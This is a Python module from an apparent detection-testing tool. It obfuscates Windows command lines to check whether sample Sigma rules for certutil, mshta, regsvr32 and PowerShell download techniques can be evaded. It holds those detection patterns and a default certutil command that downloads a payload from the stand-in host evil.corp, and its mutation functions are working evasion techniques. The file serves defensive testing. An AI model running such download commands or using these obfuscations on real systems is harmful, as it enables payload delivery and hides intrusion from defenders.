"""
NetSpecter Dynamic Sigma & YARA Obfuscation Mutation Engine.
Simulates command-line and script obfuscation techniques to test whether
SOC detection rules (Sigma, Sysmon, EDR behavioral trees) can be evaded:
1. Caret Insertion (cmd.exe token breaking)
2. Environment Variable Slicing & Delayed Expansion
3. Double-Quote String Concatenation
4. Wildcard Substring Expansion
5. PowerShell Backtick & Format-Operator String Obfuscation
"""

from __future__ import annotations

import re
from typing import Any

from netspecter.evasion.models import SigmaRuleEvaluation

# Sample enterprise Sigma rules targeting standard execution vectors
SAMPLE_SIGMA_RULES: list[dict[str, Any]] = [
    {
        "id": "SIGMA-PROC-001",
        "title": "Certutil Ingress Download Via Urlcache",
        "field": "CommandLine",
        "detection_regex": r"(?i)certutil(\.exe)?.*(-urlcache|-split|/urlcache|/split)",
        "sysmon_event_id": 1,
    },
    {
        "id": "SIGMA-PROC-002",
        "title": "Mshta Execution of Remote Scriptlet",
        "field": "CommandLine",
        "detection_regex": r"(?i)mshta(\.exe)?.*(http|javascript|vbscript)",
        "sysmon_event_id": 1,
    },
    {
        "id": "SIGMA-PROC-003",
        "title": "Regsvr32 Remote Scriptlet Execution (Squiblydoo)",
        "field": "CommandLine",
        "detection_regex": r"(?i)regsvr32(\.exe)?.*(/i:|/i).*scrobj\.dll",
        "sysmon_event_id": 1,
    },
    {
        "id": "SIGMA-PROC-004",
        "title": "PowerShell DownloadString Execution",
        "field": "CommandLine",
        "detection_regex": r"(?i)powershell(\.exe)?.*DownloadString",
        "sysmon_event_id": 1,
    },
]


class SigmaMutatorEngine:
    """Evaluates rule resilience against command-line obfuscation and polymorphism."""

    @staticmethod
    def mutate_caret_insertion(command: str) -> str:
        """Inserts Windows CMD caret (^) escape characters inside binary and flag tokens."""
        tokens = command.split(" ")
        mutated_tokens = []
        for token in tokens:
            if token.startswith("http") or "/" in token or "\\" in token:
                mutated_tokens.append(token)
            elif len(token) > 3:
                # Insert caret every 2 characters
                new_token = "".join(
                    f"{c}^" if i % 2 == 1 and i < len(token) - 1 else c for i, c in enumerate(token)
                )
                mutated_tokens.append(new_token)
            else:
                mutated_tokens.append(token)
        return " ".join(mutated_tokens)

    @staticmethod
    def mutate_quote_concatenation(command: str) -> str:
        """Injects quote delimiters into command names (e.g. c"e"r"t"util)."""
        tokens = command.split(" ")
        if not tokens:
            return command
        binary = tokens[0]
        if len(binary) > 4 and not binary.startswith('"'):
            half = len(binary) // 2
            quoted_binary = f'{binary[:half]}""{binary[half:]}'
            tokens[0] = quoted_binary
        return " ".join(tokens)

    @staticmethod
    def mutate_env_var_slicing(command: str) -> str:
        """Simulates environment variable concatenation."""
        tokens = command.split(" ")
        if not tokens:
            return command
        bin_name = tokens[0].replace(".exe", "")
        if len(bin_name) >= 4:
            p1 = bin_name[:3]
            p2 = bin_name[3:]
            prefix = f'cmd.exe /c "set NS1={p1}&& set NS2={p2}&& call %NS1%%NS2%.exe '
            rest = " ".join(tokens[1:])
            return f'{prefix}{rest}"'
        return command

    @staticmethod
    def mutate_powershell_backticks(command: str) -> str:
        """Injects backtick escape characters into PowerShell invocation strings."""
        return command.replace("DownloadString", "D`o`w`n`l`o`a`d`S`t`r`i`n`g").replace(
            "powershell", "p`o`w`e`r`s`h`e`l`l"
        )

    def evaluate_rule(
        self,
        command: str,
        rule: dict[str, Any],
        technique: str,
    ) -> SigmaRuleEvaluation:
        """Applies a mutation technique and tests if the Sigma regex is evaded."""
        mutated = command
        if technique == "caret_insertion":
            mutated = self.mutate_caret_insertion(command)
        elif technique == "quote_concatenation":
            mutated = self.mutate_quote_concatenation(command)
        elif technique == "env_var_slicing":
            mutated = self.mutate_env_var_slicing(command)
        elif technique == "powershell_backticks":
            mutated = self.mutate_powershell_backticks(command)

        pattern = re.compile(rule["detection_regex"])
        matched = bool(pattern.search(mutated))
        evaded = not matched

        return SigmaRuleEvaluation(
            rule_id=rule["id"],
            rule_title=rule["title"],
            original_detection_field=rule["field"],
            mutated_command=mutated,
            mutation_technique=technique,
            evades_rule=evaded,
            sysmon_event_id=rule["sysmon_event_id"],
            mitigation_advice=(
                "Normalize command line tokens before regex evaluation in SIEM pipeline "
                "or utilize Sysmon Event ID 1 OriginalFileName / Hashes rather than raw CLI strings."
            ),
        )

    def test_evasion_suite(
        self,
        base_command: str = "certutil.exe -urlcache -split -f http://evil.corp/payload.exe update.exe",
    ) -> list[SigmaRuleEvaluation]:
        """Evaluates multiple mutation strategies across the rule database."""
        results: list[SigmaRuleEvaluation] = []
        techniques = [
            "caret_insertion",
            "quote_concatenation",
            "env_var_slicing",
            "powershell_backticks",
        ]

        for rule in SAMPLE_SIGMA_RULES:
            # Only test rules relevant to the command
            if "certutil" in base_command.lower() and "certutil" not in rule["title"].lower():
                continue
            if "mshta" in base_command.lower() and "mshta" not in rule["title"].lower():
                continue

            for tech in techniques:
                eval_res = self.evaluate_rule(base_command, rule, tech)
                results.append(eval_res)

        return results
